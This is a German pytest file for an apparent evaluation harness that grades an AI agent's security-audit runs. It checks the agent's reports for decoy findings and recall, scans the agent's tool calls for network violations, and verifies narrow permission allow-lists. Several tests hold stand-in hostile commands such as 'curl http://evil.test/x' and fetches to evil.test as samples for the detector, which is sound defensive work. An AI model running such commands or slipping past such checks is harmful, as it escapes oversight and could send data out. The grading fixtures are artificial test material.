    """Kein Fehlalarm: `/work/src/routes/myinvoices.js` endet nicht auf `/<Köder-Datei>`."""
    befund(bericht, "src/routes/invoices.js").update(datei="/work/src/routes/myinvoices.js", stufe="P1",
                                                    status="bestätigt")
    assert not any("K2" in f for f in auswertung.pruefe_koeder(bericht, erwartung))


@pytest.mark.parametrize("status,stufe", [("Bestätigt", "P1"), ("bestätigt ", "P1"), ("bestätigt", "p1"),
                                          ("bestätigt", None), ("bestätigt", "P2"), ("unbekannt", "P3"),
                                          ("unbestätigt", "P2"), (None, "P1"), ("Bestätigt", "P1 ")])
def test_koeder_fail_closed(bericht, erwartung, status, stufe):
    befund(bericht, "src/routes/reports.js").update(status=status, stufe=stufe)
    assert any("K1" in f for f in auswertung.pruefe_koeder(bericht, erwartung))


def test_koeder_verworfen_und_verdacht_lose(bericht, erwartung):
    befund(bericht, "src/routes/reports.js").update(status=" Verworfen ", stufe=None)
    b = befund(bericht, "src/routes/avatar.js")
    b.update(status="verdacht", stufe="P1")
    b.pop("grund")
    assert auswertung.pruefe_koeder(bericht, erwartung) == []


def test_koeder_status_nfd(bericht, erwartung):
    befund(bericht, "src/routes/avatar.js").update(status=unicodedata.normalize("NFD", "unbestätigt"), stufe="P3")
    assert auswertung.pruefe_koeder(bericht, erwartung) == []


def test_recall_pfad_mit_punkten(bericht, erwartung):
    befund(bericht, "src/routes/projects.js")["datei"] = "src/routes/../routes/projects.js"
    assert auswertung.pruefe_recall(bericht, erwartung) == []
    assert [b["id"] for b in auswertung.befunde_zuordnen(bericht, erwartung)["L1"]] == ["S-1"]


def test_recall_absoluter_pfad_zaehlt_nicht(bericht, erwartung):
    befund(bericht, "src/routes/projects.js")["datei"] = "/work/src/routes/projects.js"
    assert any("L1" in f for f in auswertung.pruefe_recall(bericht, erwartung))


def test_erwartung_leer(bericht, erwartung, stream):
    """I5: Leere Erwartung besteht nicht."""
    leer = {**erwartung, "eintraege": []}
    e = alles(bericht, leer, stream)
    for d in ("TF1-D1", "TF1-D2"):
        assert e["dod"][d]["ok"] is False and any("Erwartung leer" in x for x in e["dod"][d]["details"])
    assert e["ok"] is False
    ohne_muster = {k: v for k, v in erwartung.items() if k != "verbotene_muster"}
    e = alles(bericht, ohne_muster, stream)
    assert e["dod"]["TF1-D5"]["ok"] is False and any("Erwartung leer" in x for x in e["dod"]["TF1-D5"]["details"])
    e = alles(bericht, {**erwartung, "verbotene_muster": []}, stream)
    assert e["dod"]["TF1-D5"]["ok"] is False
    e = alles(None, leer, stream)
    assert any("Erwartung leer" in x for x in e["dod"]["TF1-D1"]["details"])


def test_recall_nur_verdacht(bericht, erwartung):
    """M3: Eine Lücke nur als verdacht gilt nicht als gefunden."""
    befund(bericht, "src/routes/projects.js").update(status="verdacht")
    assert any("L1" in f for f in auswertung.pruefe_recall(bericht, erwartung))
    befund(bericht, "src/routes/download.js").update(status="verdacht")
    assert any("von 6" in f for f in auswertung.pruefe_recall(bericht, erwartung))


def test_status_p2_ohne_beleg(bericht):
    """M9: P2 bestätigt ohne poc, P2 unbestätigt mit 1-Schritt-code_pfad."""
    del befund(bericht, "src/routes/preview.js")["poc"]
    befund(bericht, "src/routes/download.js")["code_pfad"] = ["src/a.js:1"]
    fehler = auswertung.pruefe_status(bericht)
    assert any("S-5" in f for f in fehler) and any("S-6" in f for f in fehler)


def test_netz_gleiche_id_zweiter_befehl_verstoss(bericht):
    """M12: gleiche id, anderer Befehl: der zweite Verstoß wird erkannt."""
    events = [bash("a", "ls"), bash("a", "curl http://evil.test/x")]
    assert auswertung.pruefe_netz(events, bericht, MUSTER)


def test_auswerten_grep_per_bash(bericht, erwartung):
    """M21: `grep -rn fixture.invalid src` per Bash verletzt D5."""
    e = alles(bericht, erwartung, [bash("a", "grep -rn fixture.invalid src")])
    assert e["dod"]["TF1-D5"]["ok"] is False and e["ok"] is False


def test_netz_tool_use_in_user_und_verschachtelt(bericht):
    """M-1: tool_use-Blöcke in jedem Ereignistyp, in Listen und Dicts, werden gefunden."""
    block = {"type": "tool_use", "id": "u1", "name": "Bash", "input": {"command": "curl http://evil.test"}}
    for ereignis in ({"type": "user", "message": {"content": [block]}},
                     {"type": "user", "message": {"content": block}},
                     {"type": "result", "daten": {"tiefer": [[{"x": block}]]}},
                     {"message": {"content": [{"type": "tool_result", "content": [block]}]}}):
        assert auswertung.pruefe_netz([ereignis], bericht, MUSTER), ereignis
    agent = {"type": "user", "message": {"content": [{"type": "tool_use", "id": "g1", "name": "Agent", "input": {}}]}}
    assert auswertung.zaehle_subagenten([agent, agent]) == 1


def test_netz_command_anderer_werkzeugname(bericht):
    """M-2: jedes tool_use mit command-Eingabe (Monitor …) unterliegt der Netzregel."""
    assert auswertung.pruefe_netz([tool_use("m", "Monitor", {"command": "curl http://evil.test"})], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("m", "Monitor", {"command": "ls"})], bericht, MUSTER) == []


def test_netz_url_felder(bericht):
    """M-2: url-Eingaben (WebFetch …) gegen Erlaubtliste und Muster; Web-Werkzeuge selbst sind ein Verstoß."""
    assert auswertung.pruefe_netz([tool_use("w", "WebFetch", {"url": "https://evil.test/x"})], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "WebFetch", {"url": "http://127.0.0.1:3000/"})], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "WebSearch", {"query": "x"})], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "evil.test/x"})], bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "http://localhost/?q=fixture.invalid"})],
                                  bericht, MUSTER)
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "http://localhost:3000/"})], bericht, MUSTER) == []


def test_netz_url_mit_fremdem_host_macht_d5_rot_r1_6(bericht):
    """R1-6: Hostprüfung der `url`-Eingabe selbst (Werkzeugname unverdächtig, kein verbotenes Muster in der URL)."""
    fehler = auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "https://evil.test/x"})], bericht, MUSTER)
    assert any("evil.test" in f and "url" in f for f in fehler), fehler
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "http://app:3000/x"})], bericht, MUSTER) == []


# ------------------------------------------------------------------------------------ Fix-Runde 2 (T5-R2)

KOEDER_VARIANTEN = ["src/routes/invoices.js:42", "src/routes/invoices.js:42:7", "src/routes/invoices.js#L4",
                    "src/routes/invoices.js#L4-L9", "src/routes/invoices.js#L4-9", "routes/invoices.js",
                    "invoices.js", "ｓｒｃ/routes/invoices.js", "src/routes/invoices.js :42",
                    "/work/src/routes/invoices.js:42"]


@pytest.mark.parametrize("pfad", KOEDER_VARIANTEN)
def test_koeder_pfad_varianten(bericht, erwartung, pfad):
    """M-1: Zeilenangaben, verkürzte Pfade und Fullwidth entgehen der Köder-Zuordnung nicht."""
    befund(bericht, "src/routes/invoices.js").update(datei=pfad, stufe="P1", status="bestätigt",
                                                    poc=f"{POC} anfrage")
    assert any("K2" in f for f in auswertung.pruefe_koeder(bericht, erwartung))


def test_koeder_verkuerzter_pfad_andere_datei(bericht, erwartung):
    befund(bericht, "src/routes/invoices.js").update(datei="voices.js", stufe="P1", status="bestätigt")
    assert not any("K2" in f for f in auswertung.pruefe_koeder(bericht, erwartung))


@pytest.mark.parametrize("pfad", ["src/routes/projects.js:12", "src/routes/projects.js#L3-L8",
                                  "ｓｒｃ/routes/projects.js:12:3"])
def test_recall_zeilenangabe(bericht, erwartung, pfad):
    befund(bericht, "src/routes/projects.js")["datei"] = pfad
    assert auswertung.pruefe_recall(bericht, erwartung) == []


def test_recall_verkuerzter_pfad_zaehlt_nicht(bericht, erwartung):
    befund(bericht, "src/routes/projects.js")["datei"] = "projects.js"
    assert any("L1" in f for f in auswertung.pruefe_recall(bericht, erwartung))


def test_verbotene_muster_casefold(bericht):
    """M-2: Groß-/Kleinschreibung umgeht verbotene Muster weder in Bash noch in poc noch in url."""
    assert auswertung.pruefe_netz([bash("a", "echo FIXTURE.INVALID")], bericht, MUSTER)
    befund(bericht, "src/routes/projects.js")["poc"] = f"{POC} anfrage --pfad /x?h=db.Fixture.Invalid"
    assert any("S-1" in f for f in auswertung.pruefe_netz([], bericht, MUSTER))
    assert auswertung.pruefe_netz([tool_use("w", "Fetcher", {"url": "http://localhost/?q=Fixture.INVALID"})],
                                  ohne(bericht, "src/routes/projects.js"), MUSTER)
    assert auswertung.pruefe_netz([bash("a", "echo ok")], bericht, ["FIXTURE.invalid"]) == []
    assert auswertung.pruefe_netz([bash("a", "echo fixture.invalid")], bericht, ["FIXTURE.invalid"])


def test_zu_tief_verschachtelt(bericht):
    """M-3: Ein Ereignis, das zu tief verschachtelt ist, ist ein D5-Fehler und kein stilles Abbrechen."""
    wert = {"type": "tool_use", "id": "x", "name": "Bash", "input": {"command": "curl http://evil.test"}}
    for _ in range(60):
        wert = {"n": wert}
    fehler = auswertung.pruefe_netz([{"type": "user", "message": wert}], bericht, MUSTER)
    assert any("zu tief" in f for f in fehler)
    flach = {"type": "user", "message": {"a": {"b": {"c": [bash("a", "ls")]}}}}
    assert auswertung.pruefe_netz([flach], bericht, MUSTER) == []


def test_abgeschnittene_letzte_zeile_wird_geprueft(bericht, erwartung, stream, tmp_path):
    """M-5: Der Rohtext der unlesbaren letzten Zeile geht durch die Netzregel."""
    zeile = '{"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "t9", "name": "Bash", "input": {"command": "curl http://evil.test/x'
    p = tmp_path / "s.jsonl"
    p.write_text(json.dumps(bash("a", "ls")) + "\n" + zeile, encoding="utf-8")
    events, n, nur, letzte = auswertung.lade_stream_info(str(p))
    assert (n, nur, letzte) == (1, True, zeile)
    e = alles(bericht, erwartung, events, stream_uebersprungen=n, stream_nur_letzte=nur, stream_letzte_zeile=letzte)
    assert e["dod"]["TF1-D5"]["ok"] is False and any("letzte Stream-Zeile" in d for d in e["dod"]["TF1-D5"]["details"])
    muster = '{"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash", "input": {"command": "cat FIXTURE.invalid'
    e = alles(bericht, erwartung, stream, stream_uebersprungen=1, stream_nur_letzte=True, stream_letzte_zeile=muster)
    assert e["dod"]["TF1-D5"]["ok"] is False
    harmlos = alles(bericht, erwartung, stream, stream_uebersprungen=1, stream_nur_letzte=True,
                    stream_letzte_zeile='{"type": "assistant", "message": {"con')
    assert harmlos["ok"] is True and any("letzte Stream-Zeile" in d for d in harmlos["dod"]["TF1-D5"]["details"])


@pytest.mark.parametrize("kaputt", [[], "x", 0, ["befunde"], 1.5, False])
def test_bericht_kein_dict(erwartung, stream, kaputt):
    """M-6: Ein Bericht, der kein dict ist, gilt als fehlend."""
    e = alles(kaputt, erwartung, stream)
    assert e["ok"] is False
    for d in ("TF1-D1", "TF1-D2", "TF1-D3", "TF1-D5"):
        assert e["dod"][d]["ok"] is False and "kein Bericht" in e["dod"][d]["details"]



# ====================================================================================== Teil 2: run_eval.py

FAKE_CLAUDE = """#!{python}
import json, os, re, subprocess, sys, time
args = sys.argv[1:]
modus = os.environ.get("FAKE_CLAUDE_MODUS", "ok")
smoke = "--output-format" in args and args[args.index("--output-format") + 1] == "json"
with open(os.environ["FAKE_CLAUDE_LOG"], "a") as f:
    f.write(json.dumps({{"args": args, "cwd": os.getcwd(), "smoke": smoke, "env": dict(os.environ)}}) + "\\n")
if smoke:
    if modus == "smoke_fehler":
        sys.stderr.write("kaputt\\n")
        sys.exit(1)
    print(json.dumps({{"type": "result", "result": "ok", "is_error": False}}))
    sys.exit(0)
print(json.dumps({{"type": "system", "subtype": "init"}}), flush=True)
def docker_rest():
    with open(os.environ["FAKE_DOCKER_STATE"]) as f:
        zustand = json.load(f)
    zustand["container"] += ["security-audit-0a1b2c3d-p1-app", "fremder-container"]
    zustand["netze"] += ["security-audit-0a1b2c3d-p1"]
    zustand["images"] += [["security-audit-0a1b2c3d-app", "latest"]]
    if os.environ.get("FAKE_CLAUDE_FREMD"):                      # parallel laufendes echtes Audit (R1-3)
        zustand["container"] += ["security-audit-ffffffff-p1-app"]
        zustand["netze"] += ["security-audit-ffffffff-p1"]
        zustand["images"] += [["security-audit-ffffffff-app", "latest"]]
    with open(os.environ["FAKE_DOCKER_STATE"], "w") as f:
        json.dump(zustand, f)
if modus == "haengt":
    print(json.dumps({{"type": "assistant", "parent_tool_use_id": None, "message": {{"content": [
        {{"type": "tool_use", "id": "h1", "name": "Bash", "input": {{"command": "python3 -I /skill/security-audit/scripts/poc.py neu"}}}}]}}}}), flush=True)
    print(json.dumps({{"type": "user", "message": {{"content": [
        {{"type": "tool_result", "tool_use_id": "h1", "content": "0a1b2c3d\\n"}}]}}}}), flush=True)
    if os.environ.get("FAKE_CLAUDE_DOCKER_REST"):
        docker_rest()
    kind = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
    with open(os.environ["FAKE_CLAUDE_KIND"], "w") as f:
        f.write(str(kind.pid))
    time.sleep(60)
if modus in ("bericht", "docker_rest"):
    with open(os.environ["FAKE_CLAUDE_STREAM"]) as f:
        sys.stdout.write(f.read())
    ordner = os.path.join(os.environ["SECURITY_AUDIT_AUSGABE"], os.path.basename(os.getcwd()))
    os.makedirs(ordner, exist_ok=True)
    with open(os.path.join(ordner, "x.json"), "w") as f, open(os.environ["FAKE_CLAUDE_BERICHT"]) as q:
        f.write(q.read())
    for name in ("x.md", "x-agent-stats.md"):
        with open(os.path.join(ordner, name), "w") as f:
            f.write("x\\n")
    if os.environ.get("FAKE_CLAUDE_PENTEST_SPUR"):                # der Agent lief (Beleg im Ausgabeordner), obwohl der Prompt den Schalter nicht trug
        spur = os.path.join(ordner, "x-dynamisch", "pentest")
        os.makedirs(spur, exist_ok=True)
        with open(os.path.join(spur, "agent.aufrufe.jsonl"), "w") as f:
            f.write('{{"name": "anfrage", "arguments": {{}}}}\\n')
    treffer = re.search(r'projekt="([^"]*)"', args[1])           # Projektname aus dem Prompt, `_` wie in kundenbericht.escape
    name = treffer.group(1).replace("_", "\\\\_") if treffer else "Projekt"
    with open(os.path.join(ordner, "x-kunde.md"), "w", encoding="utf-8") as f:
        f.write("# Manibase · Sicherheitsprüfung " + name + "\\n")
    with open(os.path.join(ordner, "x-kunde.pdf"), "wb") as f:
        f.write(b"%PDF-1.7\\n" + b"x" * 2048 + b"\\n%%EOF\\n")
if modus == "docker_rest":
    docker_rest()
home = os.path.expanduser("~")
for rel in filter(None, os.environ.get("FAKE_CLAUDE_HOME_DATEIEN", "").split(",")):
    pfad = os.path.join(home, ".claude", rel)
    os.makedirs(os.path.dirname(pfad), exist_ok=True)
    with open(pfad, "w") as f:
        f.write("x\\n")
sys.exit(int(os.environ.get("FAKE_CLAUDE_RC", "0")))
"""

FAKE_DOCKER = """#!{python}
import json, os, sys
args = sys.argv[1:]
with open(os.environ["FAKE_DOCKER_LOG"], "a") as f:
    f.write(json.dumps(args) + "\\n")
with open(os.environ["FAKE_DOCKER_STATE"]) as f:
    z = json.load(f)
def speichern():
    with open(os.environ["FAKE_DOCKER_STATE"], "w") as f:
        json.dump(z, f)
if z.get("kaputt"):
    sys.stderr.write("Cannot connect to the Docker daemon\\n")
    sys.exit(1)
if args[:2] == ["ps", "-a"]:
    print("\\n".join(z["container"]))
elif args[:2] == ["network", "ls"]:
    print("\\n".join(z["netze"] + ["bridge", "host", "none"]))
elif args[:1] == ["images"]:
    print("\\n".join(f"{{r}}|{{t}}" for r, t in z["images"]))
elif args[:3] == ["rm", "-f", "-v"]:
    z["container"] = [c for c in z["container"] if c not in args[3:]]
    speichern()
elif args[:2] == ["network", "rm"]:
    z["netze"] = [n for n in z["netze"] if n not in args[2:]]
    speichern()
elif args[:1] == ["rmi"]:
    z["images"] = [e for e in z["images"] if f"{{e[0]}}:{{e[1]}}" not in args[1:]]    # nur Repository:Tag entfernt
    speichern()
"""


class EvalUmgebung:
    """Shim-PATH mit Fake-claude und Fake-docker; HOME, Temp-Ordner und Ausgabe liegen in tmp_path."""

    def __init__(self, tmp_path, monkeypatch):
        self.tmp = tmp_path
        shim = tmp_path / "shim"
        shim.mkdir()
        for name, vorlage in (("claude", FAKE_CLAUDE), ("docker", FAKE_DOCKER)):
            f = shim / name
            f.write_text(vorlage.format(python=sys.executable), encoding="utf-8")
            f.chmod(0o755)
        (tmp_path / "home").mkdir()
        (tmp_path / "tmp").mkdir()
        self.claude_log = tmp_path / "claude.log"
        self.docker_log = tmp_path / "docker.log"
        self.docker_state = tmp_path / "docker.json"
        self.kind = tmp_path / "kind.pid"
        self.docker_state.write_text(json.dumps({"container": [], "netze": [], "images": []}))
        monkeypatch.setenv("PATH", f"{shim}{os.pathsep}{os.environ['PATH']}")
        monkeypatch.setenv("HOME", str(tmp_path / "home"))
        monkeypatch.setattr(tempfile, "tempdir", os.path.realpath(tmp_path / "tmp"))
        for k, v in (("FAKE_CLAUDE_LOG", self.claude_log), ("FAKE_DOCKER_LOG", self.docker_log),
                     ("FAKE_DOCKER_STATE", self.docker_state), ("FAKE_CLAUDE_KIND", self.kind),
                     ("FAKE_CLAUDE_STREAM", os.path.join(TESTDATEN, "stream_ok.jsonl")),
                     ("FAKE_CLAUDE_BERICHT", os.path.join(TESTDATEN, "bericht_ok.json"))):
            monkeypatch.setenv(k, str(v))
        self.monkeypatch = monkeypatch

    def modus(self, name):
        self.monkeypatch.setenv("FAKE_CLAUDE_MODUS", name)

    def aufrufe(self, smoke=None):
        if not self.claude_log.exists():
            return []
        zeilen = [json.loads(z) for z in self.claude_log.read_text().splitlines() if z.strip()]
        return [z for z in zeilen if smoke is None or z["smoke"] is smoke]

    def docker(self):
        return [json.loads(z) for z in self.docker_log.read_text().splitlines()] if self.docker_log.exists() else []

    def temp_ordner(self):
        return [n for n in os.listdir(tempfile.tempdir) if n.startswith("eval-security-audit-")]


@pytest.fixture
def ev(tmp_path, monkeypatch):
    return EvalUmgebung(tmp_path, monkeypatch)


def _aufrufzeilen():
    """Aufrufzeilen mit `python3 …` aus SKILL.md und references/ (Zeilenanfang oder Inline-Code)."""
    dateien = [os.path.join(SKILL, "SKILL.md")]
    refs = os.path.join(SKILL, "references")
    dateien += [os.path.join(refs, n) for n in sorted(os.listdir(refs)) if n.endswith(".md")]
    zeilen = []
    for d in dateien:
        with open(d, encoding="utf-8") as f:
            for z in f.read().splitlines():
                zeilen += re.findall(r"(?:^\s*|`)(python3 [^`]+)", z)
    return zeilen


def _regel_passt(regel: str, zeile: str) -> bool:
    """Bash-Regel `Bash(<muster>)` gegen eine Zeile: `*` steht für beliebigen Text (auch `/`)."""
    muster = regel[len("Bash("):-1]
    return re.fullmatch(".*".join(re.escape(t) for t in muster.split("*")), zeile, re.S) is not None


def test_regeln_passen_zu_skill():
    skill, home, aus = "/tmp/x/.claude/skills/security-audit-eval", "/Users/test", "/tmp/x/ausgabe"
    regeln = run_eval.erlaubte_regeln(skill, aus, home, dynamisch=True)             # `replay.py` und `pentest.py` stehen in SKILL.md (nur mit dem Schalter `dynamisch`)
    bash = [r for r in regeln if r.startswith("Bash(")]
    zeilen = _aufrufzeilen()
    gesehen = {"poc": 0, "kontext": 0, "repo": 0, "rendern": 0, "add": 0, "lieferkette": 0, "ki": 0, "kundenbericht": 0, "replay": 0, "pentest": 0}
    assert len(zeilen) >= 5
    for z in zeilen:
        z = z.replace("${CLAUDE_SKILL_DIR}", skill).replace("<SKILL_DIR>", skill)
        z = z.replace("<ausgabe_ordner>/<basisname>.json", f"{aus}/repo/x.json").replace("<agent_stats_datei>", f"{aus}/x-agent-stats.md")
        if "<skript>" in z or z.rstrip().endswith(".py …"):              # allgemeine Vorlagen in Grundregel 8
            continue
        assert any(_regel_passt(r, z) for r in bash), f"keine Regel für: {z}"
        for schluessel, marke in (("poc", "/poc.py "), ("kontext", "bericht.py kontext"), ("repo", "bericht.py repo"), ("rendern", "bericht.py rendern "),
                                  ("add", "agent-stats.py add "), ("lieferkette", "/lieferkette.py "), ("ki", "/ki.py "),
                                  ("kundenbericht", "/kundenbericht.py erstellen "), ("replay", "/replay.py "), ("pentest", "/pentest.py ")):
            gesehen[schluessel] += marke in z
    assert all(gesehen.values()), gesehen                                # jede Form kommt im Skill-Text vor
    assert f"Bash(python3 -I {skill}/scripts/poc.py *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/lieferkette.py *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/ki.py *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/replay.py *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/pentest.py *)" in regeln
    ohne_schalter = run_eval.erlaubte_regeln(skill, aus, home)
    assert not any("replay.py" in r or "pentest.py" in r for r in ohne_schalter)              # ohne Schalter kein Kindprozess `claude` (DYN-TF2-D6)
    assert f"Bash(python3 -I {skill}/scripts/bericht.py kontext)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/bericht.py kontext *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/bericht.py repo)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/bericht.py repo *)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/bericht.py rendern {aus}/*)" in regeln
    assert f"Bash(python3 -I {skill}/scripts/kundenbericht.py erstellen --json {aus}/*)" in regeln
    assert f"Bash(python3 ~/.claude/skills/auto-feature/scripts/agent-stats.py add {aus}/*)" in regeln
    assert f"Bash(python3 {home}/.claude/skills/auto-feature/scripts/agent-stats.py add {aus}/*)" in regeln
    assert "Bash(ls *)" in regeln and "Bash(ls)" in regeln
    # I1: bericht.py und agent-stats.py nur in den Formen des Skills, nichts anderes (kein `rendern` oder `add` nach außen)
    for gefaehrlich in (f"python3 -I {skill}/scripts/bericht.py rendern /etc/x.json",
                        f"python3 -I {skill}/scripts/bericht.py rendern {aus}x/y.json",
                        f"python3 -I {skill}/scripts/bericht.py schreiben {aus}/a",
                        # TF4 (R1-W3): `kundenbericht.py` nur als `erstellen --json <Ausgabeordner>/…`
                        f"python3 -I {skill}/scripts/kundenbericht.py erstellen --json /etc/x.json",
                        f"python3 -I {skill}/scripts/kundenbericht.py erstellen --json {aus}x/y.json",
                        f"python3 -I {skill}/scripts/kundenbericht.py schreiben --json {aus}/a.json",
                        f"python3 -I {skill}/scripts/kundenbericht.py erstellen {aus}/a.json",
                        f"python3 {skill}/scripts/kundenbericht.py erstellen --json {aus}/a.json",
                        f"python3 -I /etc/scripts/kundenbericht.py erstellen --json {aus}/a.json",
                        f"python3 -I {skill}/scripts/kundenbericht.pyx erstellen --json {aus}/a.json",
                        f"python3 ~/.claude/skills/auto-feature/scripts/agent-stats.py add /Users/test/.zshrc --x",
                        f"python3 ~/.claude/skills/auto-feature/scripts/agent-stats.py init",
                        f"python3 {home}/.claude/skills/auto-feature/scripts/agent-stats.py add /etc/x"):
        assert not any(_regel_passt(r, gefaehrlich) for r in bash), gefaehrlich
    assert f"Write(//tmp/x/ausgabe/**)" in regeln and "Edit(//tmp/x/ausgabe/**)" in regeln
    for name in ("Glob", "Grep", "Agent", "Skill", "TodoWrite", "ToolSearch"):
        assert name in regeln
    # M-1, Härtung A7: Read nur auf den Skill-Ordner (SKILL.md, references/), den Ausgabeordner und die Arbeitskopien
    # (poc.py vorbereiten) im Temp-Ordner; weder freies Read noch das ganze Repo
    assert "Read" not in regeln
    liest = [r for r in regeln if r.startswith("Read(")]
    assert sorted(liest) == sorted([
        "Read(//tmp/x/.claude/skills/security-audit-eval/**)", "Read(//tmp/x/ausgabe/**)",
        f"Read(//{os.path.realpath(tempfile.gettempdir()).lstrip('/')}/security-audit-*/**)"])
    assert "Read(//tmp/x/**)" not in regeln
    regeln2 = run_eval.erlaubte_regeln(skill, aus, home, tmp="/t")
    assert "Read(//t/security-audit-*/**)" in regeln2 and not any(r.startswith("Read(//r/") for r in regeln2)
    # eng gefasst: kein freies Bash, kein freies Write/Edit, keine Web-Werkzeuge
    assert not {"Bash", "Write", "Edit", "WebFetch", "WebSearch"} & set(regeln)


def test_regeln_lieferkette_tf2():
    """TF2: `lieferkette.py` mit allen drei Unterbefehlen ist erlaubt (kopierter Skill, `-I`), jede Form aus SKILL.md und
    jede andere Skript-Datei nicht."""
    skill, home, aus = "/tmp/x/.claude/skills/security-audit-eval", "/Users/test", "/tmp/x/ausgabe"
    regeln = run_eval.erlaubte_regeln(skill, aus, home)
    bash = [r for r in regeln if r.startswith("Bash(")]
    assert regeln.count(f"Bash(python3 -I {skill}/scripts/lieferkette.py *)") == 1
    aufrufe = [z.replace("${CLAUDE_SKILL_DIR}", skill) for z in _aufrufzeilen() if "lieferkette.py" in z and "<skript>" not in z]
    unter = sorted({z.split("lieferkette.py ")[1].split()[0] for z in aufrufe})
    assert unter == ["abhaengigkeiten", "lieferkette", "secrets"], unter
    for z in aufrufe:
        assert any(_regel_passt(r, z) for r in bash), z
    for ok in (f"python3 -I {skill}/scripts/lieferkette.py secrets --lauf ab12cd34 --repo /tmp/r --quelle /tmp/security-audit-ab12cd34/quelle --sha {'a' * 40}",
               f"python3 -I {skill}/scripts/lieferkette.py abhaengigkeiten --lauf ab12cd34 --quelle /tmp/security-audit-ab12cd34/quelle",
               f"python3 -I {skill}/scripts/lieferkette.py lieferkette --lauf ab12cd34 --quelle /tmp/security-audit-ab12cd34/quelle"):
        assert any(_regel_passt(r, ok) for r in bash), ok
    for schlecht in (f"python3 {skill}/scripts/lieferkette.py secrets",                    # ohne -I
                     f"python3 -I /etc/scripts/lieferkette.py secrets",                    # fremder Skill-Ordner
                     f"python3 -I {skill}/scripts/gitkopie.py spiegel",                    # anderes Skript
                     f"python3 -I {skill}/scripts/lieferkette.pyx secrets",
                     f"python3 -I {skill}scripts/lieferkette.py secrets"):
        assert not any(_regel_passt(r, schlecht) for r in bash), schlecht


def test_regeln_ki_tf3():
    """TF3: `ki.py erkennen` ist erlaubt (kopierter Skill, `-I`), jede Form aus SKILL.md und jede andere Skript-Datei nicht; `poc.py modell`
    fällt unter die bestehende `poc.py`-Regel."""
    skill, home, aus = "/tmp/x/.claude/skills/security-audit-eval", "/Users/test", "/tmp/x/ausgabe"
    regeln = run_eval.erlaubte_regeln(skill, aus, home)
    bash = [r for r in regeln if r.startswith("Bash(")]
    assert regeln.count(f"Bash(python3 -I {skill}/scripts/ki.py *)") == 1
    aufrufe = [z.replace("${CLAUDE_SKILL_DIR}", skill) for z in _aufrufzeilen() if "/ki.py" in z and "<skript>" not in z]
    assert aufrufe and {z.split("ki.py ")[1].split()[0] for z in aufrufe} == {"erkennen"}
    for z in aufrufe:
        assert any(_regel_passt(r, z) for r in bash), z
    assert any(_regel_passt(r, f"python3 -I {skill}/scripts/ki.py erkennen --lauf ab12cd34 --quelle /tmp/security-audit-ab12cd34/quelle")
               for r in bash)
    modell = [z.replace("${CLAUDE_SKILL_DIR}", skill).replace("<SKILL_DIR>", skill) for z in _aufrufzeilen() if "poc.py modell" in z]
    assert modell
    for z in modell:
        assert any(_regel_passt(r, z) for r in bash), z
    for schlecht in (f"python3 {skill}/scripts/ki.py erkennen --lauf a --quelle /q",                 # ohne -I
                     f"python3 -I /etc/scripts/ki.py erkennen --lauf a --quelle /q",                 # fremder Skill-Ordner
                     f"python3 -I {skill}/scripts/ki.pyx erkennen",
                     f"python3 -I {skill}scripts/ki.py erkennen",
                     f"python3 -I {skill}/scripts/llm.py erkennen"):
        assert not any(_regel_passt(r, schlecht) for r in bash), schlecht


def test_eigene_filtert_praefix():
    assert run_eval._eigene(["mein-security-audit-x", "security-audit-ab12cd34-p1-app", "/security-audit-y",
                             "security-audit-ab12cd34-p1-app", "", "  "]) == ["security-audit-ab12cd34-p1-app", "security-audit-y"]


def test_kind_umgebung():
    basis = {"PATH": "/bin", "HOME": "/h", "CLAUDECODE": "1", "CLAUDE_EFFORT": "max",
             "CLAUDE_CODE_SESSION_ID": "s", "CLAUDE_CODE_EFFORT_LEVEL": "xhigh", "CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS": "9",
             "SECURITY_AUDIT_AUSGABE": "/alt", "SECURITY_AUDIT_OHNE": "alt", "ANDERES": "bleibt"}
    for _ in range(30):
        basis["CLAUDE_CODE_" + "".join(random.choices(string.ascii_uppercase, k=8))] = "x"
    vorher = dict(basis)
    env = run_eval.kind_umgebung(basis, "/aus", ["a", "b"])
    assert basis == vorher                                            # Eingabe unverändert
    assert not [k for k in env if k.startswith("CLAUDE_CODE_") and k != "CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS"]
    assert "CLAUDECODE" not in env and "CLAUDE_EFFORT" not in env
    assert env["CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS"] == "0"
    assert env["SECURITY_AUDIT_AUSGABE"] == "/aus" and env["SECURITY_AUDIT_OHNE"] == "a,b"
    assert env["PATH"] == "/bin" and env["HOME"] == "/h" and env["ANDERES"] == "bleibt"
    assert run_eval.kind_umgebung({}, "/aus", [])["SECURITY_AUDIT_OHNE"] == ""
    env = run_eval.kind_umgebung({"PWD": "/alt", "OLDPWD": "/davor"}, "/aus", [], cwd="/repo")    # M-3
    assert env["PWD"] == "/repo" and "OLDPWD" not in env
    assert run_eval.kind_umgebung({"PWD": "/alt"}, "/aus", [])["PWD"] == "/alt"


def test_agents_json():
    pfad = os.path.join(os.path.dirname(SKILL), "agents", "opus-xhigh.md")
    with open(pfad, encoding="utf-8") as f:
        md = f.read()
    agenten = json.loads(run_eval.agents_json(md))
    assert set(agenten) == {"opus-xhigh"}
    a = agenten["opus-xhigh"]
    assert a["model"] == "opus" and a["effort"] == "xhigh"
    assert a["description"].startswith("Opus mit Reasoning-Effort xhigh.")
